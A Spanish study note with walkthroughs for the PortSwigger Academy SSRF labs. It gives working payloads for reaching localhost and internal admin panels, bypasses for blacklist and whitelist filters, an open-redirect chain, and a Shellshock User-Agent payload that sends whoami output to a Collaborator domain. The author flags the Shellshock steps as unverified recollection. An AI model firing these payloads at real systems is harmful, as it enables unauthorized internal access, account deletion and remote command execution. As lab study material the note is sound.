---
tipo: fuente
autor: "PortSwigger"
url: "https://portswigger.net/web-security/ssrf"
formato: curso
leido: 
aliases:
  - PortSwigger SSRF
tags:
  - dominio/web
---

# @portswigger-ssrf-labs

## De qué va

Academy de PortSwigger, módulo **Server-side request forgery (SSRF)**. Siete labs: contra el propio servidor, contra back-ends internos, ciego fuera de banda, y tres de bypass de filtro (lista negra, redirección abierta, lista blanca). Ejes en [[MOC - SSRF]].

## Progresión del módulo

SSRF a localhost → a otro host interno → ciego (OOB) → bypass de lista negra → bypass vía open redirect → bypass de lista blanca → (expert) Shellshock sobre SSRF ciego.

## Labs

### Basic SSRF against the local server

> [!example]- Solución
> **Aísla:** SSRF a localhost → [[MOC - SSRF]]
>
> 1. La página de producto tiene "Check stock": `POST /product/stock` con un parámetro `stockApi` que contiene una **URL** que el server fetchea (p. ej. `http://stock.weliketoshop.net:8080/product/stock/check?productId=1&storeId=1`).
> 2. Como el server hace la petición por mí, apunto esa URL a su propio loopback para alcanzar lo que no es público.
> 3. Reemplazo `stockApi` por `http://localhost/admin` → aparece el panel de administración (que desde afuera da 401).
> 4. Leo del panel la ruta de borrado y la disparo: `stockApi=http://localhost/admin/delete?username=carlos`.
> 5. **Confirma:** carlos eliminado.

^local

### Basic SSRF against another back-end system

> [!example]- Solución
> **Aísla:** SSRF a host interno → [[MOC - SSRF]]
>
> 1. Igual al anterior, pero el panel no está en localhost sino en otra máquina de la red interna `192.168.0.0/24`, puerto 8080.
> 2. No sé qué IP. Barro el último octeto con Burp Intruder sobre `stockApi=http://192.168.0.§1§:8080/admin`.
> 3. La IP que devuelve **200** (en vez de error de conexión) aloja el panel.
> 4. Sobre esa IP: `stockApi=http://192.168.0.X:8080/admin/delete?username=carlos`.
> 5. **Confirma:** carlos eliminado.

^backend-interno

### Blind SSRF with out-of-band detection

> [!example]- Solución
> **Aísla:** SSRF ciego → [[SSRF - canal ciego]]
>
> 1. Acá el SSRF no está en `stockApi` sino en la cabecera `Referer`: el analytics del server **visita** esa URL en segundo plano, sin devolver nada.
> 2. Sin salida visible, uso Collaborator como canal: si el server resuelve/visita mi dominio, hay SSRF.
> 3. **Payload:** `Referer: http://BURP-COLLAB`.
> 4. **Confirma:** hit (DNS/HTTP) en Collaborator ⇒ SSRF ciego confirmado. El lab solo pide la interacción.

^ciego-oob

### SSRF with blacklist-based input filter bypass

> [!example]- Solución
> **Aísla:** bypass de lista negra → [[SSRF evasión - matriz de referencia]]
>
> 1. Mismo `stockApi`, pero un filtro bloquea `127.0.0.1` y `localhost` para frenar el acceso al admin local.
> 2. Lista negra = enumera lo prohibido; esquivo con representaciones equivalentes del loopback. Pruebo `http://127.1`, `http://2130706433` (decimal), `http://[::1]`, o mezclo mayúsculas que la comparación no contempla.
> 3. En este lab: usar un formato alterno y, si re-bloquea la ruta, codificar o mayusculizar. Objetivo: llegar a `/admin`.
> 4. **Payload:** `stockApi=http://127.1/admin/delete?username=carlos` (o la variante que pase; mayúsculas en `localHost` si recurre a ese nombre).
> 5. **Confirma:** carlos eliminado.

^bypass-lista-negra

### SSRF with filter bypass via open redirection

> [!example]- Solución
> **Aísla:** encadenar open redirect → [[SSRF evasión - matriz de referencia]] + [[Open redirect]]
>
> 1. Ahora `stockApi` **solo** acepta URLs del propio host — no puedo poner una IP interna directa.
> 2. Pero el propio sitio tiene un endpoint con **open redirect**: `/product/nextProduct?path=<url>` responde 302 hacia `path`.
> 3. Encadeno: apunto `stockApi` a ese endpoint del host permitido, que redirige al interno. El server sigue el redirect.
> 4. **Payload:** `stockApi=http://stock.weliketoshop.net:8080/product/nextProduct?path=http://192.168.0.12:8080/admin/delete?username=carlos`.
> 5. **Confirma:** carlos eliminado (el filtro validó el host del sitio, no el destino del redirect).

^bypass-open-redirect

### SSRF with whitelist-based input filter bypass

> [!example]- Solución
> **Aísla:** bypass de lista blanca → [[SSRF evasión - matriz de referencia]]
>
> 1. El filtro es lista blanca: solo acepta URLs cuyo host sea el dominio oficial. Hay que hacer que el **parser** crea que el host es el oficial pero resuelva a `localhost`.
> 2. Abuso de la sintaxis de URL: `user@host` (credenciales embebidas) y `#` (fragmento). El parser toma como host lo que va tras `@`; si engaño dónde empieza el fragmento, el host efectivo cambia.
> 3. Doble-codifico el `#` (`%2523`) para que pase la validación pero el fetcher lo interprete como fragmento.
> 4. **Payload:** `stockApi=http://localhost:80%2523@stock.weliketoshop.net/admin/delete?username=carlos`.
> 5. **Confirma:** carlos eliminado.

^bypass-lista-blanca

### Blind SSRF with Shellshock exploitation

> [!warning] Pasos de memoria — verificar contra el lab (expert)
> **Aísla:** SSRF ciego + Shellshock → [[SSRF - canal ciego]]
>
> 1. SSRF ciego vía `Referer` (como el lab OOB), apuntando a hosts internos que corren un CGI vulnerable a **Shellshock**.
> 2. El payload Shellshock va en el `User-Agent` (lo que el CGI mete en una variable de entorno): `() { :; }; /usr/bin/nslookup $(whoami).BURP-COLLAB`.
> 3. Barro el rango interno poniendo en `Referer` `http://192.168.0.§1§:8080` con Intruder; cuando el SSRF pega contra el host CGI vulnerable, este ejecuta el payload.
> 4. **Confirma:** el nombre de usuario llega como subdominio en el log DNS de Collaborator.

^shellshock

## Qué me llevo

- [ ] Validar → [[SSRF - canal ciego]] · [[SSRF evasión - matriz de referencia]] (`probado:` → fecha, `contexto: portswigger-academy`)
- [ ] Destinos internos típicos (metadata cloud 169.254.169.254) → [[SSRF destinos - matriz de referencia]]

## Notas

El lab de Shellshock queda marcado para verificar en vivo; el resto es de alta confianza.
